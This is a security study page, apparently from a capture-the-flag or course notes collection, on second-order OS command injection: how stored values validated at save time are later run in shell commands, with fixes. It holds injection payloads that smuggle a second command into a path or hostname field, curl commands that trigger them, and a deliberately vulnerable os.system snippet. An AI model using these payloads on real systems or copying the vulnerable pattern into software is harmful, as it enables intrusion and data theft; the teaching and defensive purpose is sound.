# Second-order injection (stored now, executed later)

**Signs**: one form **stores** a value (config, profile, log dir, hostname, filename, comment) with
validation for its *storage* context ("must be an absolute path", "must be a hostname"); a
**different** action later uses it (Ship, Run, Backup, Monitor, Export, admin review, cron).
Hint "the form only stores it, the shipper is what runs it".

## Exploit
1. Find the store and the consumer.
2. Satisfy the store-time validation **and** carry a payload:
   - "absolute path" → `/tmp/logs; cat /flag/flag`
   - "hostname" → `example.com$(cat /flag/flag)` (if only charset isn't checked)
   - "starts with http" → `http://x;id`
3. Trigger the consumer and read its output (or the place it writes to).
```bash
curl -s -d 'logdir=/tmp/logs; cat /flag/flag' $T/config
curl -s -X POST $T/ship | grep -o 'flag{[^}]*}'
```
One request is never enough — that's the tell.

## Same pattern, other interpreters
Stored XSS (admin views it), stored SQLi (value reused in a later query), stored SSTI (template
saved, rendered later), stored XXE (XML saved, parsed by a job), PHP guestbook `include`d as code
([code-injection](code-injection.md)).

Seen in: `inj11` (LogWarden: `/config` checks "starts with /", `/ship` runs
`sh -c "ls -la <logdir> && tail ..."`).

## Why it happens
Input is **validated for where it's stored** ("must be an absolute path") but later **used in a
different context** (a shell command run by another feature) without escaping for that context.
The dangerous step happens later, so it's often missed in review.
```python
if not cfg["logdir"].startswith("/"): abort(400)      # /config: "looks like a path" → stored
os.system(f"tar czf /tmp/ship.tgz {cfg['logdir']}")  # /ship: logdir = "/tmp; cat /flag/flag"
```

## Fix
```python
subprocess.run(f"ping -c 1 {host}", shell=True)                 # vulnerable: a shell parses host
subprocess.run(["ping", "-c", "1", "--", host], shell=False)    # fixed: host is one argument, no shell
```
- Validate the **shape** with an allowlist (`^[a-zA-Z0-9.-]{1,253}$` for a hostname, an IP parser).
- Better: use a library instead of a program (Python `socket`, `tarfile`, `shutil`).
- Run with least privilege (no access to `/flag`, read-only FS).
- Validate/escape **at the point of use** for that context, not only at input time.

**Explain it (exam)**: "Second-order OS command injection (CWE-78): the stored log directory passes the
'starts with /' check, then the ship action interpolates it into a shell command. Fix: no shell at the
point of use, strict path validation."
